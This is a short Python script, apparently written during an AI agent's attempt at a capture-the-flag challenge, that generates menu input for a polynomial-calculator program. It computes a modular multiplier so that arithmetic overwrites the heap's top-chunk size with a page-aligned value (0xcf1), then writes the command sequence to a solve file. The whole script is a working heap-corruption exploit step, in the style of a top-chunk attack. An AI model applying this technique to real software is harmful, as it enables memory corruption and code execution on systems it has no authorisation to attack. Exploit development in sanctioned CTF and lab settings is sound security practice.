#!/usr/bin/env python3
from pathlib import Path

MOD = 0x88000001
OLD_TOP = 0x1fcf1

def inv(x): return pow(x, -1, MOD)

target = 0xcf1  # chunksize 0xcf0 makes old_top+old_size page-aligned for old_top ...b310
c = (target * inv(OLD_TOP)) % MOD
out = []

def add_poly(idx, deg, coeff):
    out.extend(["1", str(idx), str(deg)])
    for i in range(deg + 1):
        out.append(str(coeff if i == 0 else 0))

def mul(a, b):
    out.extend(["2", str(a), str(b)])

add_poly(0, 15, 1)
add_poly(2, 16, 1)
for _ in range(14):
    mul(2, 0)
add_poly(1, 0, c)
for idx in [3, 4, 5, 6]:
    add_poly(idx, 0, 1)
mul(0, 253)
mul(1, 253)
for idx in range(7, 20):
    add_poly(idx, 0, 1)
out.append("5")
Path("/work/solve/attempt-codex-01/top_page_cf1.in").write_text("\n".join(out) + "\n")
print(f"target={target:#x} multiplier={c:#x}")
